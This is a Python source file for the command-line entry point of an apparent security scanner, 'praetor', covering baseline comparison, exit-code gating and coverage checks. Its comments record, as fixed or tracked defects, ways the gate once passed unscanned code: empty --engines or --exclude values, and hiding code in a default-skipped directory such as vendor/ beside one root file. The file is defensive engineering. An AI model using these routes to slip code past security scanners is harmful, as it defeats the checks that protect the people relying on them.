def _split_gaps(head, bases, same):
    new_gaps, old_gaps = {}, {}
    for name in sorted(head.gaps):
        held = []
        for base in bases or ():
            held.append({(item[0], item[1]) for item in (base.gaps.get(name) or ())})
        fresh, aged = [], []
        seen = set()
        for path, kind in head.gaps.get(name) or ():
            pair = (path, kind)
            if pair in seen:
                continue
            seen.add(pair)
            if _gap_is_old(head, bases, path, kind, held, same):
                aged.append(pair)
            else:
                fresh.append(pair)
        if fresh:
            new_gaps[name] = fresh
        if aged:
            old_gaps[name] = aged
    return new_gaps, old_gaps


def _apply_new_since(head, bases, fail_on):
    same = _SameFiles()
    marks, extras, gone = interpret.mark_new(head, bases)
    active = head.result["active"]
    equal_counts = {}
    for finding, mark, extra in zip(active, marks, extras):
        if mark == "new":
            finding.baseline_state = "new"
        elif _file_changed_against_a_base(head, bases, finding.file, same):
            finding.baseline_state = "known-file-changed"
        else:
            finding.baseline_state = "known"
        if extra:
            equal_counts[id(finding)] = extra
    new_skipped = _new_refused(head, bases, same)
    # Reports turn `\` into `/`, so these names cannot be compared with a base.
    # A folder that cannot be listed is also never treated as old.
    seen_skip = set(new_skipped)
    for path, kind in _walk_refusals(head.meta["target"]):
        pair = (path, kind)
        if pair not in seen_skip:
            seen_skip.add(pair)
            new_skipped.append(pair)
    new_skipped = sorted(new_skipped)
    skipped_new = [{"file": path, "kind": kind} for path, kind in new_skipped]
    new_n = sum(1 for f in active if f.baseline_state == "new")
    known_n = sum(1 for f in active if f.baseline_state in ("known", "known-file-changed"))
    new_refused = {(item["file"], item["kind"]) for item in skipped_new}
    old_skipped = sorted(
        (path, kind) for path, kind in head.refused.items()
        if (path, kind) not in new_refused)
    unread_in_base = [set(_rel_unread(base)) for base in bases]
    head_unread = _rel_unread(head)
    new_unread = [rel for rel in head_unread
                  if not _unread_is_old(head, bases, rel, unread_in_base, same)]
    old_unread_files = [rel for rel in head_unread
                        if _unread_is_old(head, bases, rel, unread_in_base, same)]
    new_gaps, old_gaps = _split_gaps(head, bases, same)
    new_unexamined, old_unexamined = _split_notes(
        head, bases, _UNEXAMINED_RULES, same)
    # JSON skipped_new also names a new file that was not examined.
    seen_skip = {(item["file"], item["kind"]) for item in skipped_new}
    for path, rule in new_unexamined:
        pair = (path, rule)
        if pair not in seen_skip:
            seen_skip.add(pair)
            skipped_new.append({"file": path, "kind": rule})
    skipped_new = sorted(skipped_new, key=lambda item: (item["file"], item["kind"]))
    new_partial, _old_partial = _split_notes(
        head, bases, _PARTIAL_READ_RULES, same)
    names = set()
    for base in bases:
        for name, _s, _d in core.engine_blind_spots(base.engine_meta):
            names.add(name)
    blind_in_base = [name for name in sorted(names)
                     if _engine_blind_in_a_base(bases, name)]
    comparison = report.Comparison(
        equal_counts=equal_counts,
        gone=gone,
        new_gaps=new_gaps,
        old_gaps=old_gaps,
        new_skipped=list(new_skipped),
        old_skipped=old_skipped,
        new_unread=new_unread,
        old_unread=old_unread_files,
        blind_in_base=blind_in_base,
        fail_on=fail_on or "",
        new_unexamined=new_unexamined,
        old_unexamined=old_unexamined,
        new_partial=new_partial,
    )
    old_unread = []
    for name in sorted(head.gaps):
        if _engine_excused(comparison, name):
            old_unread.extend(
                path for path, _kind in (comparison.old_gaps.get(name) or ())
                if path is not None)
    head.meta["compare"] = {
        "new": new_n,
        "known": known_n,
        "gone": gone,
        "old_unread_files": sorted(set(old_unread)),
        "skipped_new": skipped_new,
        "hidden": 0,
        "could_not_tell": False,
        "base_engines": [
            {name: {"status": (info or {}).get("status"),
                    "detail": (info or {}).get("detail")}
             for name, info in (base.engine_meta or {}).items()}
            for base in bases
        ],
    }
    return comparison


def _engine_excused(comparison, name):
    return bool(comparison.old_gaps.get(name)) and not comparison.new_gaps.get(name)


def _compare_exit3_reasons(scan, comparison, gate_findings, fail_on):
    """Facts that make --new-since exit 3 with --fail-on. Built once for the gate and SARIF."""
    reasons = []
    named_pairs = set()
    named_paths = set()

    for name, status, detail in core.engine_blind_spots(scan.engine_meta):
        if not _engine_excused(comparison, name):
            old_gaps = comparison.old_gaps.get(name) or ()
            new_gaps = comparison.new_gaps.get(name) or ()
            # The detail names the first unread file of os.walk. That order
            # changes with the file system, so an old file can appear as the
            # cause when this engine also has a new unread file.
            name_new_files = (
                any(path is not None for path, _kind in old_gaps)
                and bool(new_gaps)
                and all(path is not None for path, _kind in new_gaps)
            )
            if name_new_files:
                n = len({path for path, _kind in new_gaps})
                line = (f"praetor: ENGINE BLIND -- {name} [{status}] did not measure "
                        f"the target, and the gap is not old: {n} new or changed "
                        f"file(s) were not read by this engine.")
            else:
                line = (f"praetor: ENGINE BLIND -- {name} [{status}] did not measure "
                        f"the target, and the gap is not old: {detail}")
            kinds = {kind for _path, kind in (scan.gaps.get(name) or ())}
            if name == "sast" and ("Timeout" in kinds or "timeout" in str(detail).lower()):
                line += " Raise PRAETOR_SEMGREP_TIMEOUT if the tree needs more time."
            fresh = []
            for path, kind in new_gaps:
                pair = (kind, path)
                if pair in named_pairs:
                    continue
                named_pairs.add(pair)
                if path is not None:
                    named_paths.add(path)
                fresh.append((path, kind))
            if fresh:
                line += " " + _named(report._gap_shown(name, path, kind)
                                     for path, kind in fresh)
            elif name_new_files:
                line += " They are named above."
            reasons.append(line)

    skipped = comparison.new_skipped
    if skipped:
        line = ("praetor: NEW OR CHANGED FILE WAS SKIPPED -- "
                + _named(f"{kind} {path}" for path, kind in skipped))
        if any(kind == "oversize" for _path, kind in skipped):
            line += " Raise --max-file-size to read a file skipped for size."
        if any(kind == "backslash-in-name" for _path, kind in skipped):
            line += (" The name cannot be compared; the file must be renamed.")
        reasons.append(line)

    unexamined = comparison.new_unexamined or []
    if unexamined:
        line = ("praetor: NEW FILE WAS NOT EXAMINED -- "
                + _named(dict.fromkeys(path for path, _rule in unexamined)))
        if any(rule == "mcp-manifest-unparsed" for _path, rule in unexamined):
            line += " Comments and last commas must go."
        reasons.append(line)

    if fail_on:
        threshold = core.Severity.parse(fail_on)
        new_at_level = [
            f for f in gate_findings
            if f.baseline_state == "new" and f.severity >= threshold
        ]
        sure_new = [f for f in new_at_level if f.engine not in comparison.blind_in_base]
        if new_at_level and not sure_new:
            reasons.append(
                "praetor: CANNOT TELL IF THEY ARE NEW -- every new finding at or "
                f"above {fail_on} is from an engine that was blind in a base.")
    else:
        new_at_level = []
        sure_new = []

    if (scan.scope_stats.get("skipped_code_files", 0) > 0
            and scan.scope_stats.get("kept_code_files", 0) == 0):
        reasons.append(
            "praetor: NO CODE WAS EXAMINED -- every source file in this target "
            "is inside a skipped directory, so --fail-on has no basis to pass.")

    new_unread = [path for path in comparison.new_unread if path not in named_paths]
    if new_unread:
        reasons.append(
            "praetor: NEW UNREADABLE FILE -- " + _named(new_unread))

    excused = any(_engine_excused(comparison, name)
                  for name, _s, _d in core.engine_blind_spots(scan.engine_meta))
    if not core.engines_that_measured(scan.engine_meta) and not excused:
        reasons.append(
            "praetor: NOTHING WAS MEASURED -- no engine examined this target, so "
            "--fail-on has no basis to pass.")

    return reasons, sure_new


def _exit_new_since(args, target, scan, comparison, gate_findings, nothing_examined,
                    reasons=None, sure_new=None):
    """Exit code for --new-since with --fail-on. First matching row wins."""
    if nothing_examined:
        _emit_nothing_examined(target, args)
        return 3

    if reasons is None or sure_new is None:
        reasons, sure_new = _compare_exit3_reasons(
            scan, comparison, gate_findings, args.fail_on)

    for line in reasons:
        sys.stderr.write(report.printable(line) + "\n")

    partial = comparison.new_partial or []
    if partial:
        sys.stderr.write(report.printable(
            "praetor: READ ONLY IN PART -- "
            + _named(dict.fromkeys(path for path, _rule in partial))) + "\n")

    if sure_new:
        sys.stderr.write(report.printable(
            "praetor: NEW FINDING -- " + _named(f.file for f in sure_new)) + "\n")
        return 1
    if reasons:
        return 3
    return 0


def main(argv=None):
    args = parse_args(argv if argv is not None else sys.argv[1:])
    if args.only_new_script:
        path = os.path.abspath(only_new_script_path())
        if not os.path.isfile(path):
            sys.stderr.write("praetor: this install does not hold the only-new script\n")
            return 2
        sys.stdout.write(path + "\n")
        return 0
    run_started = time.monotonic()

    target = os.path.abspath(args.target)
    if args.new_since:
        usage = _new_since_usage_error(args, target)
        if usage:
            sys.stderr.write(usage)
            return 2
    elif not os.path.exists(target):
        sys.stderr.write(f"praetor: target not found: {target}\n")
        return 2

    engines = ALL_ENGINES if args.engines.strip().lower() == "all" else \
        [e.strip().lower() for e in args.engines.split(",") if e.strip()]
    for e in engines:
        if e not in ALL_ENGINES:
            sys.stderr.write(f"praetor: unknown engine '{e}' (valid: {', '.join(ALL_ENGINES)})\n")
            return 2
    # An empty selection is not a scan. `--engines ""` used to parse to [], leave
    # every engine `disabled` -- a gate-TRUSTED status -- and exit 0 on a tree
    # containing a live credential. A typo was rejected here; the empty string
    # sailed through, so `--engines "$ENGINES"` with the variable unset was a
    # silent false clean. This is the diagnostic; the guarantee is the
    # measured-engine floor in the exit-code block below.
    if not engines:
        sys.stderr.write(
            f"praetor: --engines selected nothing (valid: {', '.join(ALL_ENGINES)}, or 'all').\n"
            "  An empty selection scans nothing and is never a clean result. If a CI "
            "variable expanded to empty here, that is the bug.\n"
        )
        return 2

    # The SAME shape as `--engines ""`, one flag over, and it survived the fix
    # that was written to close the class. `--exclude ""` compiles to
    # `re.compile("")`, which matches every path, so the walker returns zero
    # files, every engine is handed an empty list, every engine returns without
    # raising, and every engine reports `ok` -- a MEASURED status. Measured
    # 2026-08-13 on a tree holding a live-shaped key: control `Files (text): 1`
    # / exit 1; with `--exclude ""` `Files (text): 0` / exit 0.
    # ⇒ Found by an independent reader AFTER this file's author had written a
    # comment claiming the class was closed. See the file-count floor below,
    # which is the guarantee; this is only the diagnostic.
    if any(pattern == "" for pattern in (args.exclude or [])):
        sys.stderr.write(
            "praetor: --exclude was given an empty pattern, which matches every path.\n"
            "  That excludes the entire tree and scans nothing, which is never a clean "
            "result. If a CI variable expanded to empty here, that is the bug.\n"
        )
        return 2
    _log(args.quiet, f"praetor {VERSION}: scanning {target}")

    base_scans = []
    comparison = None
    if args.new_since:
        for base in args.new_since:
            base_scans.append(_scan_tree(
                os.path.abspath(base), args, engines, identities=True))
        scan = _scan_tree(target, args, engines, identities=True)
        comparison = _apply_new_since(scan, base_scans, args.fail_on)
        scan.meta["duration_seconds"] = round(time.monotonic() - run_started, 3)
    else:
        scan = _scan_tree(target, args, engines)
    result = scan.result
    meta = scan.meta
    engine_meta = scan.engine_meta
    scope_stats = scan.scope_stats
    _walked_nothing = scan.walked_nothing
    file_count = scan.file_count
    unreadable = scan.unreadable
    unreadable_binary = scan.unreadable_binary

    # 🔴 What the GATE judges, captured BEFORE --min-severity edits the list.
    # --min-severity is a DISPLAY filter and --fail-on is a GATE, and they were
    # reading the same mutated list, so the display filter silently narrowed the
    # gate: `--min-severity CRITICAL --fail-on HIGH` removed every HIGH finding
    # from result["active"] and then found nothing at/above HIGH -- exit 0 on a
    # target with a live HIGH-severity leaked credential, with both flags doing
    # exactly what their help text says. Reproduced before this line existed.
    #
    # `--fail-on HIGH` means "fail if a HIGH exists", not "fail if a HIGH
    # survived the reporting threshold". Only findings the interpreter FILTERED
    # (false positives, suppressed with a stated reason) stay out of the gate --
    # that exclusion is auditable; this one was invisible.
    gate_findings = list(result["active"])

    # min-severity filtering (moves below-threshold active findings out of the active list)
    min_sev = core.Severity.parse(args.min_severity)
    hidden = 0
    if min_sev > core.Severity.INFO:
        keep, dropped = [], 0
        for f in result["active"]:
            if f.severity >= min_sev:
                keep.append(f)
            else:
                dropped += 1
        hidden = dropped
        result["active"] = keep
        result["total_active"] = len(keep)
        result["summary"] = {s.label: 0 for s in core.Severity}
        for f in keep:
            result["summary"][f.severity.label] += 1
    compare_reasons = None
    compare_sure_new = None
    if comparison is not None:
        comparison.hidden = hidden
        meta["compare"]["hidden"] = hidden
        # SARIF is written before the exit code, so the compare facts are
        # recorded here and read by both.
        self_discovered = any(
            getattr(f, "engine", "") in _SELF_DISCOVERING_ENGINES for f in gate_findings
        )
        nothing_for_compare = scan.walked_nothing and not self_discovered
        compare_reasons, compare_sure_new = _compare_exit3_reasons(
            scan, comparison, gate_findings, args.fail_on or "")
        meta["compare"]["could_not_tell"] = bool(
            nothing_for_compare or compare_reasons)

    # -- output ---------------------------------------------------------------
    text = report.render_text(result, meta, comparison=comparison)
    js = report.render_json(result, meta)
    # `meta` is what render_json embeds; SARIF needs the same facts plus the
    # schema version, so it is read back out of the rendered document rather
    # than rebuilt -- two constructions of the same thing drift.
    sarif_doc = sarif.render_sarif(result, dict(meta, schema_version=report.SCHEMA_VERSION))

    if args.out:
        os.makedirs(args.out, exist_ok=True)
        # Concurrent scans sharing one --out use last-writer-wins semantics;
        # each artifact is nevertheless published atomically, so readers see
        # only a complete prior or complete new report, never a torn write.
        _atomic_write_text(os.path.join(args.out, "praetor-report.txt"), text)
        _atomic_write_text(os.path.join(args.out, "praetor-report.json"), js)
        _atomic_write_text(os.path.join(args.out, "praetor-report.sarif"), sarif_doc)
        _log(args.quiet, f"  reports written to {args.out}")

    # A console that cannot show a character must not cost the whole report.
    if hasattr(sys.stdout, "reconfigure"):
        sys.stdout.reconfigure(errors="backslashreplace")
    if args.format in ("text", "both"):
        print(text)
    if args.format in ("json", "both"):
        print(js)
    if args.format == "sarif":
        print(sarif_doc)

    # -- exit code ------------------------------------------------------------
    # 🔴 "NOTHING WAS EXAMINED" MUST MEAN NOTHING, NOT NO TEXT FILE. This
    # condition was `not scan_files`, the TEXT walk alone. That was survivable
    # only because the floor sat after the findings check and a model-only scan
    # never reached it; moving the floor above `has_findings` exposed the
    # narrowness immediately, as two model-engine tests going red.
    #
    # A target holding one `.pkl` and no text file has been measured -- by the
    # model engine, over its own walk. Reporting "0 files were opened" there
    # would be false, and it would fail a legitimate scan. Every list an engine
    # actually reads is counted here, so adding a sixth engine with its own walk
    # means adding it to this line, and nothing else enforces that.
    # 🔴 "NOTHING WAS EXAMINED" MUST MEAN NOTHING, AND TWO ENGINES DO NOT USE
    # THESE LISTS AT ALL. `sast` is handed the target DIRECTORY and semgrep does
    # its own discovery; `sca` reads manifests it finds itself. Neither honours
    # --max-file-size or --exclude.
    #
    # An audit measured the consequence of leaving them out: a target with a
    # real `shell=True` and an `eval()` in it, scanned with `--engines sast
    # --fail-on LOW --max-file-size 1`, returned exit 1 before this block moved
    # and exit 3 after -- while the report above printed the same two real
    # findings, and stderr said "0 files were opened, so --fail-on has no basis
    # to pass." Both codes are non-zero so no gate was disarmed, but 1 means
    # "act on this finding" and 3 means "the environment was broken", and the
    # scan had measured the tree perfectly well.
    #
    # ⚠️ SAFE BECAUSE A SELF-DISCOVERING ENGINE THAT COULD NOT RUN IS CAUGHT
    # ELSEWHERE. An unavailable semgrep is a blind spot and `blind` returns 3 on
    # its own; this term only says that a walk finding no files is not evidence
    # about a scan those walks never fed.
    walked_nothing = _walked_nothing
    # 🔴 A FINDING, NOT A MEMBERSHIP TEST. The first version of this line read
    # `not (_SELF_DISCOVERING_ENGINES & set(engines))`, and `ALL_ENGINES` contains
    # both of them -- so the intersection was non-empty in EVERY DEFAULT SCAN and
    # `nothing_examined` was constant False. The floor, both `return 3` sites and
    # the diagnostic were unreachable by default. An audit measured it: a single
    # file holding a live-shaped AWS secret key, scanned with `--max-file-size 1
    # --fail-on HIGH`, went from exit 3 with "NOTHING WAS EXAMINED" to exit 0 with
    # no output at all.
    #
    # It failed for the exact reason `core.engines_that_measured` warns about in
    # its own docstring: an engine's PRESENCE, like its `ok` status, is a trust
    # token and not a measurement. `sca` reporting `not-applicable` disarmed the
    # floor while examining nothing.
    #
    # ⇒ A finding FROM one of those engines is evidence they examined something.
    # It cannot be satisfied by a silence, which is the property the floor needs.
    #
    # ⚠️ ERRS TOWARD 3, deliberately. An engine that examined the tree and found
    # nothing is indistinguishable here from one that examined nothing -- so a
    # scan whose walks opened ZERO files still reports "did not complete safely
    # enough to pass", which is true of the text engines regardless.
    self_discovered = any(
        getattr(f, "engine", "") in _SELF_DISCOVERING_ENGINES for f in gate_findings
    )
    nothing_examined = walked_nothing and not self_discovered

    # 🔴 The gate reads engine STATUS, not just findings. An engine that errored
    # or was unavailable produced zero findings for a reason that has nothing to
    # do with the target being clean -- and before 2026-08-12 this block consulted
    # result["active"] alone, so a scan whose SAST engine died returned exit 0,
    # byte-identical to a fully-measured clean run. The information already
    # existed in engine_meta and reached the report; it never reached the
    # decision. Found by an independent reader of this file, not by its author.
    if args.new_since and args.fail_on:
        return _exit_new_since(
            args, target, scan, comparison, gate_findings, nothing_examined,
            reasons=compare_reasons, sure_new=compare_sure_new)

    if args.fail_on:
        threshold = core.Severity.parse(args.fail_on)
        has_findings = any(f.severity >= threshold for f in gate_findings)
        # F40: blind-spot detection used to run only AFTER the findings check
        # returned, so a real finding sitting next to a blind engine printed
        # exit 1 with no stderr trace that anything else was also unmeasured --
        # even though meta.engines in the JSON report carried the truth the
        # whole time. Computed and printed here, BEFORE either return, so the
        # diagnostic always appears when something is blind. The exit code is
        # unchanged either way: 1 still outranks 3 (test_real_findings_outrank_
        # degradation asserts this is deliberate), this only fixes what a human
        # reading stderr can see.
        blind = core.engine_blind_spots(engine_meta)
        if blind and not args.allow_degraded:
            sys.stderr.write(
                "praetor: SCAN DEGRADED -- --fail-on cannot pass a scan that was not "
                "fully measured.\n"
            )
            for name, status, detail in blind:
                sys.stderr.write(report.printable(f"  [{status}] {name}: {detail}") + "\n")
            if has_findings:
                sys.stderr.write(
                    "  A real finding was also reported above -- that verdict stands "
                    "(exit 1), but other engines were blind and may be hiding more.\n"
                )
            else:
                sys.stderr.write(
                    "  A zero from an engine that did not run is not a clean result. "
                    "Re-run once the engine is available, or pass --allow-degraded to "
                    "gate on findings alone.\n"
                )
        # 🔴 THE ZERO-FILES FLOOR OUTRANKS `has_findings`, and ONLY it does.
        # "1 outranks 3" is the documented rule everywhere else in this block,
        # because a real finding is the more actionable signal. That reasoning
        # needs a real finding, and when the walker opened ZERO files no finding
        # can be about the target's content -- only about the coverage failure
        # itself.
        #
        # It became reachable when the oversized-file disclosure was added: a
        # byte cap below every file now emits a COVERAGE note, `--fail-on INFO`
        # saw a finding, and exit 3 ("nothing was examined") silently became
        # exit 1 ("a finding exists"). Both are non-zero, so no gate was
        # disarmed -- but 3 names the cause and 1 hides it behind a note about
        # the cause. The more specific diagnosis wins.
        if nothing_examined and not args.allow_degraded:
            _emit_nothing_examined(target, args)
            return 3
        if has_findings:
            return 1
        if blind and not args.allow_degraded:
            return 3
        # 🔴 THE ONLY TERM IN THIS BLOCK THAT IS A MEASUREMENT RATHER THAN A
        # STATUS WORD. An engine handed an empty file list returns without
        # raising and reports `ok` -- so "an engine measured" was itself just
        # another trust token, and `--exclude ""` walked straight through the
        # floor written one commit earlier to close exactly this class:
        #   control                 -> Files (text): 1, exit 1 (live key found)
        #   --exclude ""            -> Files (text): 0, exit 0
        #   --max-file-size 1       -> Files (text): 0, exit 0
        # `len(scan_files)` cannot be satisfied by a silence, so it catches the
        # routes that empty the tree ENTIRELY -- an empty exclude regex, a byte
        # cap below every file, an empty directory.
        #
        # 🔴 IT CATCHES EXACTLY-ZERO AND NOTHING ELSE, AND ONE FILE DEFEATS IT.
        # An earlier version of this comment claimed it covered "every route that
        # empties the tree ... including routes nobody has thought of yet." That
        # was false when written -- the third false safety claim in this area, all
        # by the author of the fix. Measured on unmutated HEAD, all four engines:
        #   credential in vendor/, nothing else       -> exit 3   (floor fires)
        #   same tree + ONE README.md at the root     -> exit 0   file_count=1
        #   same credential at the top level          -> exit 1
        # `core.DEFAULT_SKIP_DIRS` is 36 directory names the walker will not enter,
        # and THE SCANNED TREE CHOOSES ITS OWN DIRECTORY NAMES. So hiding code in a
        # directory called `vendor` and leaving one unrelated file at the root
        # satisfies this floor completely.
        # ⇒ This is a floor against a scan that measured NOTHING. It is NOT a
        # guarantee that anything meaningful was measured, and it must never be
        # described as one. The skip-list evasion is tracked separately; it is
        # older than this floor and is not closed by it.
        # Checked BEFORE the measured-engine floor because zero files examined
        # is the root cause and the more actionable diagnosis.
        # Reached only in a run WITHOUT --fail-on; the gated path checks the same
        # condition above, before `has_findings`. One emitter, called from both,
        # so the two paths cannot drift into saying different things.
        if nothing_examined and not args.allow_degraded:
            _emit_nothing_examined(target, args)
            return 3
        # 🔴 THE SCOPE FLOOR. The floor above catches a tree emptied ENTIRELY and
        # nothing else -- "one file defeats it" is stated in its own comment, and
        # that is precisely how this defect survived. Measured on a real npm
        # tarball 2026-08-22: 81 files, `dist/` pruned by DEFAULT_SKIP_DIRS, the
        # two files left at the root were `README.md` and `package.json`, and
        # `--fail-on HIGH` returned 0. Re-run with the directory renamed: 80 files
        # read, 10 findings. The clean result was an artefact of the skip list.
        #
        # The predicate is NOT a ratio. Measured across real trees, a ratio cannot
        # separate the two cases: this repository itself skips 3,721 files and
        # keeps 174 -- a 21x ratio that is entirely healthy, because `target/` and
        # `.git/` hold no source. The npm tarball skipped 78 and kept 2. What
        # actually distinguishes them is whether ANY CODE WAS READ:
        #
        #     this repo    kept_code=93   skipped_code=0     -> measured
        #     docker-zulip kept_code=19   skipped_code=0     -> measured
        #     npm tarball  kept_code=0    skipped_code=78    -> NOT measured
        #
        # ⚠️ FAIL-SAFE DIRECTION: an extension missing from core.CODE_EXTS makes a
        # tree look LESS measured, so an unclassified language degrades toward
        # "we did not read code", never toward a clean pass. That is why the set
        # is narrow and why `.json` and `.md` are deliberately absent from it.
        if (scope_stats.get("skipped_code_files", 0) > 0
                and scope_stats.get("kept_code_files", 0) == 0
                and not args.allow_degraded):
            skipped = scope_stats.get("skipped_dirs", {})
            worst = ", ".join(
                f"{d}/ ({n} files)"
                for d, n in sorted(skipped.items(), key=lambda kv: -kv[1])[:4]
            )
            sys.stderr.write(
                "praetor: NO CODE WAS EXAMINED -- every source file in this target "
                "is inside a skipped directory, so --fail-on has no basis to pass.\n"
            )
            sys.stderr.write(
                f"  target: {target}\n"
                f"  files read: {file_count}, of which code: 0\n"
                f"  code files skipped: {scope_stats.get('skipped_code_files', 0)}\n"
                f"  skipped directories: {worst or '(none)'}\n"
            )
            sys.stderr.write(
                "  If this is a DISTRIBUTED artifact (an unpacked npm tarball, a "
                "released bundle), dist/ is the shipped code and not build output: "
                "re-run with --no-default-skips. Pass --allow-degraded to gate on "
                "findings alone.\n"
            )
            return 3
        # 🔴 A BACKSTOP, NOT THE PRIMARY ENFORCEMENT -- stated plainly so nobody
        # mistakes which line is load-bearing.
        #
        # The primary enforcement is `_status_after_reading`, which refuses to
        # report `ok` for an engine that could not decode/open a file; the
        # existing degraded path then returns 3. All three engines that read
        # bytes off disk (secrets/aisec via `read_text`+`unreadable`, model via
        # `read_bytes`+`unreadable_binary`) are wrapped, so on today's code this
        # block is unreachable.
        #
        # It is kept because that wrapping is an ENUMERATION -- three call
        # sites, by hand, across TWO accumulators -- and this repository's whole
        # history is enumerations missing their next member (this block itself
        # grew from "two call sites" to "three, across two accumulators" when
        # `model` was added; the same fate awaits whichever engine comes after
        # it). A future engine that calls `read_text`/`read_bytes` without the
        # wrapper, or introduces a THIRD accumulator nobody adds here, would
        # otherwise reach the gate reporting `ok`. This catches it.
        # ⚠️ It cannot catch an engine that opens files WITHOUT `read_text`/
        # `read_bytes`; that route bypasses the recording entirely and nothing
        # here sees it.
        if (unreadable or unreadable_binary) and not args.allow_degraded:
            total_unreadable = len(unreadable) + len(unreadable_binary)
            sys.stderr.write(
                f"praetor: {total_unreadable} FILE(S) COULD NOT BE READ -- they were "
                "selected for scanning and no engine could decode/open them, so this "
                "scan did not cover its whole target.\n"
            )
            for path, why in (unreadable + unreadable_binary)[:5]:
                sys.stderr.write(
                    report.printable(f"  {os.path.relpath(path, target)}: {why}") + "\n")
            if total_unreadable > 5:
                sys.stderr.write(f"  ... and {total_unreadable - 5} more\n")
            sys.stderr.write(
                "  An undecodable/unopenable file is a BLIND SPOT, not a clean file. "
                "Exclude them deliberately with --exclude, or pass --allow-degraded to "
                "gate on findings alone.\n"
            )
            return 3
        # 🔴 A whole-scan floor, not a per-engine one. Reached only when every
        # engine holds an individually TRUSTED status and none of them looked at
        # anything -- `disabled` and `not-applicable` are trustworthy silences,
        # and a scan made entirely of trustworthy silences is not a measured
        # scan. Checked AFTER the degraded path so that case keeps its own
        # diagnosis. Keyed on the property, not on `--engines ""`, the spelling
        # that demonstrated it, so any future route to this state fails too.
        if not core.engines_that_measured(engine_meta) and not args.allow_degraded:
            sys.stderr.write(
                "praetor: NOTHING WAS MEASURED -- no engine examined this target, so "
                "--fail-on has no basis to pass.\n"
            )
            for name in sorted(engine_meta or {}):
                info = engine_meta[name] or {}
                sys.stderr.write(report.printable(
                    f"  [{info.get('status', '?')}] {name}: {info.get('detail', '')}") + "\n")
            sys.stderr.write(
                "  Every engine's silence was individually trustworthy and none of "
                "them ran. That is not a clean result.\n"
            )
            return 3
    elif not args.allow_degraded:
        # Report-only means findings do not choose the exit code. It does not mean
        # an enabled engine that launched and broke can be reported as a successful
        # run: `praetor . && deploy` must stop on that malfunction. Do NOT reuse
        # engine_blind_spots here -- an unavailable runtime is the deliberate normal
        # Windows carve-out in core.NON_MALFUNCTION_STATUSES and stays visible in
        # the report without forcing every report-only scan non-zero.
        broken = core.engine_malfunctions(engine_meta)
        if broken:
            sys.stderr.write("praetor: ENGINE MALFUNCTION -- the scan did not complete.\n")
            for name, status, detail in broken:
                sys.stderr.write(report.printable(f"  [{status}] {name}: {detail}") + "\n")
            sys.stderr.write(
                "  This is a report-only run, not permission to treat a broken engine "
                "as a successful scan. Re-run after repair, or pass --allow-degraded "
                "to knowingly accept the blind spot.\n"
            )
            return 3
    return 0


if __name__ == "__main__":
    try:
        sys.exit(main())
    except KeyboardInterrupt:
        sys.exit(2)
    except Exception:
        # Exit 1 means a completed scan found active findings.  Preserve the
        # traceback and reserve 2 for an entry-point failure that wrote no report.
        traceback.print_exc()
        sys.exit(2)
